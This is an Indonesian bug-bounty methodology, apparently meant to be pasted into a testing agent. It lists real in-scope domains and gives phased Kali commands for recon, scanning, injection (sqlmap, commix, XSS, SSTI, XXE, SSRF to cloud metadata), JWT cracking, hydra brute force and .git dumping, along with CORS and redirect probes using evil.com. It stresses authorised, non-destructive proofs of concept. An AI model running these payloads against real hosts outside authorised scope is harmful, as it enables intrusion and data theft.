# ROADMAP BUG HUNTING — 7 FASE (Hermes Kali Arsenal)

> **Target placeholder:**

ELIGIBLE — TYPE DOMAIN

https://www.onlineaccount.net — Critical
https://workflows.corporatetools.com — Critical
https://workflows-livechat.corporatetools.com — Critical
https://v2.corporatetools.com — Critical
https://v2-workflows-public.corporatetools.com — Critical
https://v2-legal.corporatetools.com — Critical
https://v2-chat.corporatetools.com — Critical
https://v2-api.corporatetools.com/ — Critical
https://usersapiv2.epik.com — Critical
https://tokenizer.onlineaccount.net — Critical (card network test numbers only)
https://stageline.corporatetools.com — Critical
https://stageline-api.corporatetools.com — Critical
https://securepay.onlineaccount-payments.com — Critical (test cards only)
https://rdapd.epik.com — Critical
https://quickpay.registeredagentsinc.com — Critical
https://quickpay.northwestregisteredagent.com — Critical
https://quickpay.corporatetools.com — Critical
https://mcp.northwestregisteredagent.com — Critical
https://m1.corporatetools.com — Critical
https://legal-portal.corporatetools.com — Critical
https://legal-api.corporatetools.com — Critical
https://id.registeredagentsinc.com — Critical
https://id.northwestregisteredagent.com — Critical
https://id.epik.com — Critical
https://id.corporatetools.com — Critical
https://iam.corporatetools.com — Critical
https://esign.corporatetools.com — Critical
https://embed.securepay.onlineaccount-payments.com — Critical (test cards only)
https://digitalwallets.corporatetools.com — Critical
https://ct-frontend.corporatetools.com — Critical
https://con-troll.epik.com — Critical
https://comms-livechat.corporatetools.com — Critical
https://api.epik.com — Critical
https://api.corporatetools.com — Critical
https://api.agentprocessing.com — Critical
https://api-authed.epik.com — Critical
https://adm.epik.com — Critical
https://accounts.registeredagentsinc.com — Critical
https://accounts.northwestregisteredagent.com — Critical
https://accounts.epik.com — Critical
https://2fa-enroll.corporatetools.com — Critical
https://www.registeredagentsinc.com — High
https://www.epik.com — High
https://www.corporatetools.com — High
https://workflows-frontend-livechat.corporatetools.com — High
https://registeredagentsinc.com — High
https://rdap.epik.com — High
https://rdap-whois.epik.com — High
https://profiler.corporatetools.com — High
https://notifications.corporatetools.com — High
https://northwestregisteredagent.com — High
https://nameliquidate.com — High
https://mobile-messaging-api.corporatetools.com — High
https://id-2.epik.com — High
https://id-1.epik.com — High
https://icarus-public.corporatetools.com — High
https://icarus-callbacks.corporatetools.com — High
https://gamma.kc.epik.com — High
https://epsilon.kc.epik.com — High
https://epik.com — High
https://dipswitch.corporatetools.com — High
https://delta.kc.epik.com — High
https://ct-reports.corporatetools.com — High
https://comms-email-webhooks.corporatetools.com — High
https://chat.corporatetools.com — High
https://chat-agent.corporatetools.com — High
https://cartographer.corporatetools.com — High
https://builder.corporatetools.com — High
https://builder-api.corporatetools.com — High
https://beta.kc.epik.com — High
https://ats.corporatetools.com — High
https://alpha2.kc.epik.com — High
https://alpha.kc.epik.com — High
https://www.agentprocessing.com — Medium
https://workflows-qa.corporatetools.com — Medium
https://v2-beta.corporatetools.com — Medium
https://tokenizertest.corporatetools.com — Medium (test cards only, do not pivot)
https://registrar.epik.com — Medium
https://meet2.corporatetools.com — Medium
https://industry-insights-api.corporatetools.com — Medium
https://escrow.epik.com — Medium
https://corp-appointment-scheduling.com — Medium
https://v2-api-docs.corporatetools.com — Low
https://suspended.epik.com — Low
https://static.onlineaccount.net — Low
https://static.corporatetools.com — Low
https://scout.corporatetools.com — Low
https://notifications-gem.corporatetools.com — Low
https://notifications-docs.corporatetools.com — Low
https://notifications-coverage.corporatetools.com — Low
https://my.epik.com — Low
https://docs-userapi.epik.com — Low
https://data-map-client-docs.corporatetools.com — Low

ELIGIBLE — TYPE WILDCARD

*.onlineaccount.net — Low
*.epik.com — Low
*.corporatetools.com — Low
---

---

## PETA ALUR ESKALASI (ringkas)

```
FASE 0  Setup sesi + logging
   │
FASE 1  Recon ──────────► ketemu versi lawas / subdomain dangling? ─► cek CVE / takeover ─► FASE 4/5
   │                      ketemu URL+parameter?                      ─► umpan ke FASE 4
   │
FASE 2  Content discovery ► login/upload/admin/API/.git ketemu?     ─► tandai jalur ke FASE 4
   │
FASE 3  Vuln scanning ────► nuclei/nikto hit?                        ─► verifikasi manual ─► FASE 4
   │
FASE 4  Injection & logic ► SETIAP kelas bug: Sinyal ─► Uji dalam ─► kalau positif ─► FASE 5
   │
FASE 5  Validasi PoC (non-destruktif) ► screenshot + request + video
   │
FASE 6  Triage + CVSS 3.1
   │
FASE 7  Laporan (template YWH)
```

**Prinsip "nemu bug → makin dalam":** begitu sebuah sinyal positif muncul di suatu link/parameter, agent **tidak lanjut ke target lain dulu** — ia turun ke uji yang lebih dalam untuk kelas bug itu sampai dapat PoC yang bisa dilaporkan, baru kembali ke antrean.

---

## FASE 0 — SETUP SESSION

**Tujuan:** direktori sesi terpisah + semua output ter-log.

```bash
export TARGET="example.com"          # ← GANTI ke aset sendiri / in-scope
export SESS="$HOME/sessions/${TARGET//\//_}_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$SESS"/{recon,scan,inject,exploit,triage,report,loot}
cd "$SESS"
exec > >(tee -a "$SESS/full.log") 2>&1
echo "[+] Session: $SESS  Target: $TARGET  $(date)"
```

---

## FASE 1 — RECONNAISSANCE (pasif + aktif ringan)


**Tujuan:** kenali teknologi, WAF, subdomain, dan kumpulkan URL + parameter.

**Tool arsenal:** `whatweb` `wafw00f` `lbd` `finalrecon` `parsero` `subfinder` `assetfinder` `findomain` `amass` `metagoofil` `spiderfoot` `gospider` `uro` (+ `httpx`, `katana` kalau tersedia — sangat direkomendasikan).

```bash
# 1A — Fingerprint & WAF
whatweb -a3 "https://$TARGET"            --log-brief="$SESS/recon/whatweb.txt"
wafw00f  "https://$TARGET"               -o "$SESS/recon/waf.txt"

# 1B — DNS / TLS / robots
finalrecon --url "https://$TARGET" --headers --whois --dns --sslinfo -o "$SESS/recon/finalrecon/"
parsero -u "$TARGET" -sb                 | tee "$SESS/recon/robots.txt"

# 1C — Subdomain enum (hanya kalau subdomain memang in-scope)
subfinder   -d "$TARGET" -all -silent  -o "$SESS/recon/subs_subfinder.txt"
assetfinder --subs-only "$TARGET"      >  "$SESS/recon/subs_assetfinder.txt"
findomain   -t "$TARGET" -u            "$SESS/recon/subs_findomain.txt"
cat "$SESS"/recon/subs_*.txt | sort -u >  "$SESS/recon/subs_all.txt"
httpx -l "$SESS/recon/subs_all.txt" -silent -sc -title -tech-detect -o "$SESS/recon/live_hosts.txt"

# 1D — Crawl + normalisasi URL (sumber parameter buat fase berikutnya)
gospider -s "https://$TARGET" -d 2 -c 10 -t 5 --quiet -o "$SESS/recon/gospider/"
cat "$SESS"/recon/gospider/* 2>/dev/null | grep -oE 'https?://[^ ]+' | uro > "$SESS/recon/urls_clean.txt"
grep -E '\?|=' "$SESS/recon/urls_clean.txt" > "$SESS/recon/urls_params.txt"   # URL ber-parameter
```
- Enumerasi endpoint, form, API, parameter, teknologi, header keamanan
  (CSP, HSTS, X-Frame-Options, CORS). Petakan semua fungsi autentikasi.

## 1. Analisis Method HTTP  → endpoint: [ENDPOINT]
- Uji ganti method: GET → POST/PUT/DELETE/PATCH/OPTIONS/HEAD.
- Amati status code, response body, header `Allow`, perilaku otorisasi.
- Cek verb tampering untuk bypass auth + header override:
  `X-HTTP-Method-Override`, `X-Method-Override`.

## 2. Pengujian Form Login  → url: [URL_LOGIN]
- SQLi deteksi: `' OR '1'='1' -- `, boolean (`' AND 1=1 --` vs `' AND 1=2 --`),
  error-based, time-based (`' OR SLEEP(3)-- `) untuk konfirmasi non-destruktif.
- Auth-bypass / mass assignment: `admin=true`, `role=admin`, `isAdmin=1`.
- Session: fixation, prediktabilitas token, remember-me, bypass MFA.
- JWT: `alg=none`, weak secret, `kid` injection, token tak diverifikasi.
- Default/weak credentials.

## 3. Tamper Data (GET & POST)  → parameter: [PARAMETER]
- Tiap parameter (URL, body, header, cookie): ubah nilai & amati respons.
- IDOR/BOLA: `id=1` → `id=2`, akses objek akun lain (pakai CREDS A & B).
- Privilege escalation: `role=user` → `role=admin`.
- Injeksi per konteks: reflected → XSS; URL param → SSRF/open redirect;
  template → SSTI; karakter khusus → SQLi/command injection.
- Catat reflected parameter & perubahan respons mencurigakan.

## 4. Analisis Kode Sisi Klien
- Review HTML/JS: API/secret key, komentar, endpoint tersembunyi, source maps,
  feature flag, hardcoded credential, logic flaw validasi klien.
- Parse JS bundle untuk rute/endpoint internal yang tak tampak di UI.

# OUTPUT
Tabel: severity (CVSS) | endpoint | deskripsi | langkah reproduksi |
PoC request/response | dampak | remediasi.

# ======================================================================
# TOOLS CLI
# ("Tamper Data" lama sudah pensiun → pakai Burp Suite / OWASP ZAP /
#  Caido / mitmproxy sebagai proxy intersep modern)
# ======================================================================

# -- Recon & discovery
subfinder -d target.com | httpx                 # subdomain hidup
katana -u https://target                        # crawl endpoint
gau target.com ; waybackurls target.com         # URL historis
ffuf -u https://target/FUZZ -w wordlist.txt -mc all -fc 404   # dir/endpoint
arjun -u https://target/api/endpoint            # parameter tersembunyi

# -- Method tampering (inti "tamper data")
curl -i -X PUT     https://target/api/users/1 -H "Authorization: Bearer $TOKEN"
curl -i -X DELETE  https://target/api/users/1
curl -i -X OPTIONS https://target/api/users/1                 # lihat header Allow
curl -i -X POST    https://target/api/users/1 -H "X-HTTP-Method-Override: DELETE"
# -- Auth / JWT
jwt_tool <TOKEN> -T                             # tampering alg=none, dll
hashcat -m 16500 jwt.txt wordlist.txt           # crack secret lemah (offline)

### Pembelajaran & Pohon Keputusan — FASE 1
| Sinyal yang ditemukan | Artinya | LANJUT KE |
|---|---|---|
| `whatweb` menunjukkan versi software lawas (mis. WordPress 5.x, nginx tua) | Mungkin ada CVE publik | `searchsploit <produk versi>` → kalau ada PoC → **FASE 4/5** |
| Subdomain hidup dengan CNAME ke layanan pihak ketiga yang tidak dipakai | Kandidat **subdomain takeover** | `nuclei -t takeovers/` atau `subjack` → **FASE 3/5** |
| `robots.txt` / sitemap membocorkan path admin/backup | Attack surface tersembunyi | umpan path ke **FASE 2** |
| `urls_params.txt` berisi banyak parameter | Titik suntik injeksi | umpan ke **FASE 4** (XSS/SQLi/SSRF/LFI) |
| WAF terdeteksi (`wafw00f`) | Payload perlu di-encode/di-tamper | catat; nanti pakai `--tamper` di sqlmap / encoding di dalfox |

---

## FASE 2 — CONTENT DISCOVERY & PEMETAAN ATTACK SURFACE

**Tujuan:** temukan direktori, endpoint, **form login/register/reset**, upload, panel admin, API, dan parameter tersembunyi.

**Tool arsenal:** `ffuf` `feroxbuster` `dirsearch` `gobuster` `arjun` `wfuzz` `wpscan` `joomscan` `davtest`.

```bash
# 2A — Directory brute force (rate-limited, sopan)
ffuf -u "https://$TARGET/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
     -t 20 -rate 30 -mc 200,204,301,302,307,401,403 -o "$SESS/scan/ffuf.json" -of json

feroxbuster -u "https://$TARGET" -w /usr/share/wordlists/dirb/common.txt \
     -t 15 --rate-limit 30 -d 2 -o "$SESS/scan/feroxbuster.txt"

# 2B — Parameter discovery (parameter tersembunyi = bug tersembunyi)
arjun -u "https://$TARGET/" -m GET,POST -oJ "$SESS/scan/arjun.json"

# 2C — File sensitif yang sering bocor
ffuf -u "https://$TARGET/FUZZ" -mc 200 -w <(printf '%s\n' \
     .git/HEAD .env .env.bak config.php.bak backup.zip .DS_Store \
     wp-config.php.save server-status actuator/env .svn/entries) \
     -o "$SESS/scan/sensitive.json" -of json

# 2D — CMS (kalau whatweb mendeteksi WP/Joomla)
wpscan --url "https://$TARGET" --enumerate vp,vt,u --plugins-detection passive -o "$SESS/scan/wpscan.txt"
```

### Pembelajaran & Pohon Keputusan — FASE 2
| Sinyal | LANJUT KE |
|---|---|
| **Form login / register / reset password** | **FASE 4 → Broken Auth** (dan uji IDOR setelah punya sesi) |
| **Form upload file** | **FASE 4 → RCE** (uji unggah webshell / ekstensi bypass) |
| **Panel admin / endpoint API** (`/api/`, `/admin/`, `/graphql`) | **FASE 4 → IDOR/BOLA & Privilege Escalation** |
| `.git/HEAD`, `.env`, `*.bak` HTTP 200 | **FASE 4 → Exposed Secrets** (dump repo/config) |
| Parameter baru dari `arjun` | **FASE 4 → Injection** (uji tiap parameter) |
| Endpoint yang mem-fetch URL (`?url=`, `?img=`, `?next=`) | **FASE 4 → SSRF / Open Redirect** |

---

## FASE 3 — VULNERABILITY SCANNING (identifikasi kandidat)

**Tujuan:** sapu cepat untuk kandidat kerentanan. **Semua hasil = kandidat, wajib verifikasi manual.**

**Tool arsenal:** `nmap` `nuclei` `nikto` `wapiti` `sslscan`/`sslyze` `crlfuzz` `subjack` `wcvs`.

```bash
# 3A — Port & service
nmap -sV -T4 --top-ports 1000 -oA "$SESS/scan/nmap_tcp" "$TARGET"

# 3B — Nuclei (NON-INTRUSIF: tanpa template dos/fuzz/intrusive)
nuclei -u "https://$TARGET" \
  -t cves/ -t exposures/ -t misconfiguration/ -t takeovers/ -t default-logins/ \
  -severity critical,high,medium -rate-limit 30 -o "$SESS/scan/nuclei.txt"

# 3C — Scanner web klasik
nikto  -h "https://$TARGET" -Tuning 123bde -o "$SESS/scan/nikto.txt"
wapiti -u "https://$TARGET" -f txt -o "$SESS/scan/wapiti.txt" --flush-session --max-scan-time 600

# 3D — TLS & takeover
sslscan "$TARGET" | tee "$SESS/scan/sslscan.txt"
subjack -w "$SESS/recon/subs_all.txt" -t 20 -ssl -o "$SESS/scan/subjack.txt"
```

### Pembelajaran — FASE 3
Setiap baris hit dari nuclei/nikto dipetakan ke kelas bug, lalu diverifikasi di **FASE 4** subbagian yang sesuai. Jangan pernah lapor temuan nuclei mentah-mentah tanpa reproduksi manual + dampak nyata — itu alasan nomor satu laporan ditolak sebagai "informational".

---

## FASE 4 — INJECTION, LOGIC & EKSPLOITASI PER KELAS BUG (INTI)

Format tiap kelas: **Apa itu → Sinyal (lanjut) → Uji lebih dalam → PoC valid (minimal) → Eskalasi.**

### 4.1 XSS — Reflected / Stored / DOM
- **Sinyal:** input kamu muncul di response tanpa di-encode (`<`, `"`, `'` lolos).
- **Uji:**
```bash
echo "https://$TARGET/search?q=test" | kxss | tee "$SESS/inject/xss_kxss.txt"
dalfox url "https://$TARGET/search?q=FUZZ" --mining-dom --deep-domxss -o "$SESS/inject/xss_dalfox.txt"
```
- **PoC valid (non-destruktif):** `"><script>alert(document.domain)</script>` atau penanda di console. **Jangan** curi cookie orang — bukti `document.domain` sudah cukup. Stored XSS: tunjukkan payload persist + eksekusi di akun lain milikmu.
- **Eskalasi:** DOM XSS via sumber→sink berbahaya; stored XSS di field yang dilihat admin → *account takeover* (buktikan konseptual, jangan targetkan admin asli).

### 4.2 SQL Injection & Code Injection (SQL/PHP/OS command)
- **Sinyal:** error DB, perbedaan respons boolean, atau delay pada payload `' OR SLEEP(5)-- -`.
- **Uji (mulai risk rendah):**
```bash
sqlmap -u "https://$TARGET/item?id=1" --batch --level 2 --risk 1 \
       --random-agent --threads 2 --output-dir="$SESS/inject/sqlmap/"
# OS command injection:
commix -u "https://$TARGET/ping?host=127.0.0.1" --batch
```
- **PoC valid:** buktikan akses, bukan isi. Pakai `--banner`, `--current-user`, `--current-db`, atau `--count` satu tabel. **Jangan `--dump` massal / `--os-shell`** di scope nyata.
- **Eskalasi:** SQLi → baca `--is-dba` → (di lab) file read/write → RCE. Command injection → **RCE langsung** (buktikan dengan `id`/`whoami`).

### 4.3 SSTI — Server-Side Template Injection
- **Sinyal:** `{{7*7}}` atau `${7*7}` → respons berisi `49`.
- **Uji:**
```bash
sstimap -u "https://$TARGET/page?name=test" --level 3
```
- **PoC valid:** identifikasi engine (Jinja2/Twig/Freemarker) + evaluasi aritmetika. Untuk impact: jalankan `id` **hanya di aset sendiri/lab**.
- **Eskalasi:** SSTI → **RCE** (ini hampir selalu Critical).

### 4.4 LFI / RFI
- **Sinyal:** parameter `?file=`/`?page=` mengembalikan isi file saat diberi `../`.
- **Uji:**
```bash
ffuf -u "https://$TARGET/?page=FUZZ" -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
     -mc 200 -fs 0 -o "$SESS/inject/lfi.json" -of json
```
- **PoC valid:** tampilkan file **jinak** sebagai bukti (`/etc/hostname`, atau file aplikasi non-sensitif). Di aset sendiri boleh `/etc/passwd`.
- **Eskalasi:** LFI + log poisoning / `php://filter` / wrapper → **RCE**; RFI → eksekusi remote (Critical).

### 4.5 XXE — XML External Entity
- **Sinyal:** endpoint menerima XML dan mem-parse entity.
- **Uji (OOB pakai collaborator milikmu):**
```bash
cat > "$SESS/inject/xxe.xml" <<'XML'
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "https://YOUR-COLLAB.oast.site/x">]>
<foo>&xxe;</foo>
XML
curl -s -X POST -H "Content-Type: application/xml" --data-binary @"$SESS/inject/xxe.xml" \
     "https://$TARGET/api/xml" -o "$SESS/inject/xxe_resp.txt"
```
- **PoC valid:** callback ke collaborator-mu (bukti parsing entity eksternal), atau baca file jinak.
- **Eskalasi:** XXE → file read → **SSRF** internal → metadata cloud (buktikan hanya di aset sendiri).

### 4.6 SSRF / XSPA
- **Sinyal:** server mem-fetch URL yang kamu kontrol (`?url=`, `?webhook=`, `?img=`).
- **Uji (pakai canary milikmu — JANGAN langsung metadata di pihak ketiga):**
```bash
interactsh-client -v &                 # dapatkan domain .oast.site milikmu
curl -s "https://$TARGET/fetch?url=https://YOUR-COLLAB.oast.site/ssrf" -o /dev/null
```
- **PoC valid:** callback DNS/HTTP ke canary = bukti SSRF. Untuk impact internal, **di aset sendiri** barulah arahkan ke `http://169.254.169.254/latest/meta-data/` atau port internal.
- **Eskalasi:** SSRF → port-scan internal (XSPA) → akses metadata cloud / kredensial IAM → sering **Critical**.

### 4.7 IDOR / BOLA (Broken Object Level Authorization)
- **Sinyal:** ID objek bisa diganti (`/api/user/1001`, `?invoice=5582`) dan mengembalikan data.
- **Uji (DUA akun milikmu: A dan B):**
```bash
# Login sbg akun A, ambil token A. Coba akses objek milik akun B pakai token A.
curl -s -H "Authorization: Bearer $TOKEN_A" "https://$TARGET/api/user/$ID_B" -w " [%{http_code}]\n"
```
- **PoC valid:** objek akun B terbaca/termodifikasi pakai sesi akun A — **keduanya akunmu**. **Jangan** loop enumerasi ID user asli.
- **Eskalasi:** IDOR tulis → **Privilege Escalation** (ubah role/field); IDOR massal PII = Critical (buktikan konsep dgn 2 akunmu, jangan tarik data nyata).

### 4.8 Broken Authentication & Session Management
- **Sinyal:** JWT lemah, cookie tanpa flag, reset token tebak-able, tak ada rate-limit.
- **Uji:**
```bash
jwt_tool "$JWT" -M at                        # mode serangan otomatis
jwt_tool "$JWT" -X a                         # uji 'alg:none'
jwt_tool "$JWT" -C -d /usr/share/wordlists/rockyou.txt   # crack secret HS256
# Brute-force TERBATAS, pakai akunmu sendiri, hormati rate-limit:
hydra -l akunmu@mail.com -P tutup10.txt "$TARGET" https-post-form "/login:user=^USER^&pass=^PASS^:F=invalid"
```
- **PoC valid:** forge JWT untuk **user-mu sendiri**, atau tunjukkan reset-token predictable pakai akunmu.
- **Eskalasi:** `alg:none` / secret lemah → forge token admin → **auth bypass total** (Critical); reset flaw → account takeover.

### 4.9 CORS Misconfiguration
- **Sinyal:**
```bash
curl -s -I -H "Origin: https://evil.com" "https://$TARGET/api/me" | grep -i "access-control-"
```
Reflects `Access-Control-Allow-Origin: https://evil.com` **dan** `Allow-Credentials: true`.
- **PoC valid:** halaman HTML di origin-mu yang membaca data **akunmu sendiri** lewat CORS.
- **Eskalasi:** pencurian data sesi lintas origin → setara info disclosure/ATO tergantung data.

### 4.10 CSRF (dengan dampak nyata)
- **Sinyal:** aksi state-changing (ganti email/password, transfer) tanpa token anti-CSRF / SameSite longgar.
- **PoC valid:** form auto-submit di origin-mu yang mengubah setting **akun uji-mu**; tunjukkan perubahan berhasil.
- **Eskalasi:** CSRF ganti email → reset password → **account takeover**.

### 4.11 Open Redirect
- **Sinyal:**
```bash
for p in url next redirect return dest continue; do
  curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" "https://$TARGET/login?$p=https://evil.com"
done
```
- **PoC valid:** redirect ke domain eksternal yang kamu kontrol.
- **Eskalasi:** chain dengan **OAuth** (curi `code`/token) atau sebagai gadget **SSRF** → naikkan severity dari Low ke High.

### 4.12 Privilege Escalation (horizontal & vertikal)
- **Sinyal:** parameter `role=`, `isAdmin=`, `user_id=` di body; **mass assignment** saat update profil.
- **PoC valid (pakai akun low-priv milikmu):** kirim field tambahan (`"role":"admin"`) → cek apakah akunmu naik hak. Horizontal = akses objek peer (lihat IDOR, pakai 2 akunmu).
- **Eskalasi:** user biasa → admin = **Critical**.

### 4.13 Business Logic Errors
- **Sinyal:** alur bisa dilewati/diputar — harga bisa negatif, kupon dipakai ulang, step checkout di-skip, **race condition** pada saldo/stok.
- **Uji:** mostly manual + proxy (Burp/Caido). Race condition: kirim banyak request paralel (Burp **Turbo Intruder**, atau `ffuf`/`xargs -P`).
- **PoC valid:** tunjukkan outcome yang melanggar aturan bisnis (mis. beli seharga 0, saldo dobel) di **akun uji-mu**.
- **Eskalasi:** dampak finansial langsung sering High–Critical; jelaskan kerugian nyata ke bisnis.

### 4.14 Exposed Secrets / Credentials / Sensitive Info
- **Sinyal:** `.git` terekspos, API key di JS, `.env` 200, repo publik bocor.
- **Uji:**
```bash
# .git terekspos → dump repo
git-dumper "https://$TARGET/.git/" "$SESS/loot/gitdump/"
# Rahasia di source / repo
trufflehog filesystem "$SESS/loot/gitdump/" --json > "$SESS/loot/trufflehog.json"
gitleaks detect -s "$SESS/loot/gitdump/" -r "$SESS/loot/gitleaks.json"
```
- **PoC valid:** tunjukkan rahasia yang bocor + **konfirmasi hati-hati** bahwa format valid. **Jangan** pakai kredensial hidup untuk login/akses data — itu melewati batas. Laporkan sebagai leak + lokasi.
- **Eskalasi:** key cloud aktif → akses layanan → bisa Critical (buktikan scope seminimal mungkin, mis. `aws sts get-caller-identity` di key milikmu).

### 4.15 RCE — Remote Code Execution (titik temu)
RCE biasanya **hasil eskalasi** dari: upload webshell (4.2/4.4), SSTI (4.3), LFI+log poisoning (4.4), command injection (4.2), deserialization, atau CVE software (FASE 1/3). **PoC valid = output perintah jinak** (`id`, `hostname`) — **jangan** pasang backdoor persisten, jangan sentuh data. Ini selalu Critical.

### 4.16 Mobile Info Leak (tanpa rooting)
- **Tool:** `apktool`, `jadx-gui`, `MobSF` (static), `adb logcat`.
- **Uji:** decompile APK → cari **hardcoded secret**, endpoint, API key, cleartext traffic (`android:usesCleartextTraffic`), **exported components** tanpa proteksi, data sensitif di `SharedPreferences`/log.
```bash
apktool d app.apk -o "$SESS/loot/apk/"
jadx -d "$SESS/loot/apk_src/" app.apk
grep -rniE "api[_-]?key|secret|password|token|http://" "$SESS/loot/apk_src/" | head
```
- **PoC valid:** tunjukkan baris kode/strings yang membocorkan rahasia + verifikasi tanpa menyalahgunakannya.

---

## FASE 5 — EXPLOIT VALIDATION (PoC NON-DESTRUKTIF)

**Tujuan:** bukti yang diterima triager: request + response + screenshot + **video (wajib untuk YWH)**.

```bash
# Screenshot bukti (contoh XSS)
chromium --headless --screenshot="$SESS/exploit/xss_evidence.png" --window-size=1280,800 \
  "https://$TARGET/search?q=%3Cscript%3Ealert(document.domain)%3C/script%3E" 2>/dev/null

# Simpan request+response mentah sebagai bukti
curl -s -D "$SESS/exploit/poc_headers.txt" "https://$TARGET/..." -o "$SESS/exploit/poc_body.txt"
```
**Disiplin:** satu bukti yang jelas > sepuluh percobaan berisik. Rekam video alur reproduksi (OBS/`recordmydesktop`). Untuk OOB (SSRF/XXE/blind) simpan log `interactsh-client` sebagai bukti callback.

---

## FASE 6 — TRIAGE & SEVERITY (CVSS 3.1)

```bash
cat "$SESS"/inject/*.txt "$SESS"/exploit/* 2>/dev/null > "$SESS/triage/raw_findings.txt"
grep -iE "critical|high|vulnerable|cve-|exposed|leak|injection|idor|ssrf|rce" \
     "$SESS/triage/raw_findings.txt" | sort -u > "$SESS/triage/candidates.txt"
```

| Severity | Contoh |
|---|---|
| **Critical** | RCE, auth bypass total, SSRF→metadata/kredensial, SQLi akses massal, IDOR massal PII |
| **High** | Stored XSS, LFI file sensitif, IDOR 1 objek, CSRF→ubah state penting, CORS+creds, privesc |
| **Medium** | Reflected XSS, open redirect ter-chain, info disclosure terbatas |
| **Low** | Header misconfig, verbose error, bocor via robots.txt |

**Hitung CVSS jujur** — pertimbangkan dampak nyata ke perusahaan & user. Vektor contoh RCE:
`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` (9.8). Jangan overestimate; itu merugikan reputasimu di program.

---

## FASE 7 — LAPORAN (Template YWH)

Isi template Markdown ini per temuan (cocok untuk form YesWeHack):

```markdown
## [Judul singkat & jelas, mis. "Stored XSS di kolom nama profil"]

**Bug type:** <pilih: XSS / IDOR / SSRF / ...>
**Scope:** <aset in-scope>
**Endpoint:** `<URL/path terdampak>`
**Vulnerable part:** <parameter / header / body / file>
**Part name:** <nama field>
**Payload:** `<payload / PoC request>`
**Technical environment:** Kali Linux 2025.x, Chromium, Burp Suite, Nuclei v3.x
**Application fingerprint:** <hasil whatweb/header>
**CVE:** <jika ada>

### CVSS 3.1
`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:.../C:.../I:.../A:...` — **Score: X.X**

### Description
<deskripsi umum kerentanan + komponen terdampak>

### PoC — Preconditions
<akun / setup awal; sebutkan ini pakai 2 akun uji milik peneliti>

### PoC — Step by step
1. ...
2. ...
3. ...

### PoC — Payloads / Requests
​```http
<request mentah bukti>
​```

### PoC — Video
<WAJIB — tanpa video laporan ditolak>

### Impact
<dampak keamanan NYATA; sebut apakah 1 user atau banyak user terdampak — tanpa klaim teoretis>

### Remediation
<saran perbaikan + best practice (mis. output encoding, parameterized query, cek otorisasi object-level)>
```

Template HTML ringkas (opsional, untuk arsip lokal):

```bash
OUT="$SESS/report/${TARGET//\//_}.html"
cat > "$OUT" <<HTML
<!DOCTYPE html><html><head><meta charset="utf-8"><title>Bug Report — $TARGET</title>
<style>body{font-family:system-ui;max-width:900px;margin:2rem auto;line-height:1.6}
h1{border-bottom:2px solid #333}h2{color:#1a4d8f;margin-top:2rem}
table{border-collapse:collapse;width:100%}th,td{border:1px solid #ccc;padding:.5rem}
code,pre{background:#f5f5f5;padding:.2rem .4rem;border-radius:3px}
.c{color:#b00020;font-weight:bold}.h{color:#d35400;font-weight:bold}</style></head><body>
<h1>Bug Report — $TARGET</h1>
<p><b>Scope:</b> $TARGET &middot; <b>Date:</b> $(date +%Y-%m-%d)</p>
<h2>Ringkasan</h2>
<table><tr><th>Severity</th><th>Jumlah</th></tr>
<tr><td class="c">Critical</td><td>—</td></tr><tr><td class="h">High</td><td>—</td></tr></table>
<h2>Temuan</h2><p>(isi per template di atas)</p>
</body></html>
HTML
echo "[+] Report: $OUT"
```

---

## REKOMENDASI TOOL (enak, modern, valid) — dipetakan ke fase

| Fase | Wajib punya | Alternatif/pelengkap |
|---|---|---|
| Recon | `subfinder`, `httpx`, `katana`/`gospider`, `whatweb`, `wafw00f` | `amass`, `findomain`, `uro` |
| Discovery | `ffuf`, `feroxbuster`, `arjun` | `dirsearch`, `gobuster`, `git-dumper` |
| Scanning | `nuclei`, `nmap`, `nikto` | `wapiti`, `sslyze` |
| Injection/XSS | `dalfox`, `sqlmap`, `kxss` | `commix`, `sstimap`, `ghauri` |
| Auth/JWT | `jwt_tool`, `hydra` (terbatas) | `authz` plugin Burp |
| OOB/SSRF/XXE | `interactsh-client` | Burp Collaborator |
| Secrets | `trufflehog`, `gitleaks` | `gitxray` |
| Mobile | `MobSF`, `jadx`, `apktool` | `adb logcat` |
| Proxy manual (inti) | **Burp Suite** atau **Caido** | ZAP |
| Lab latihan | `juice-shop-start`, `dvwa-start` | PortSwigger Academy, HTB |

> **Proxy manual (Burp/Caido) adalah otak operasi.** Scanner mempercepat, tapi bug bernilai tinggi (logic, IDOR, auth) hampir selalu ditemukan manual lewat proxy sambil mengamati request/response.

---

## CHECKLIST ESKALASI ( tempel di agent )

- [ ] Mulai pasif, naik bertahap?
- [ ] Setiap parameter dari recon diuji di FASE 4?
- [ ] Sinyal positif → turun lebih dalam SEBELUM pindah target?
- [ ] PoC minimal & non-destruktif (akun sendiri, 1 record)?
- [ ] Bukti lengkap: request + response + screenshot + video?
- [ ] CVSS dihitung jujur, tidak overestimate?
- [ ] Laporan isi semua field YWH + remediation?
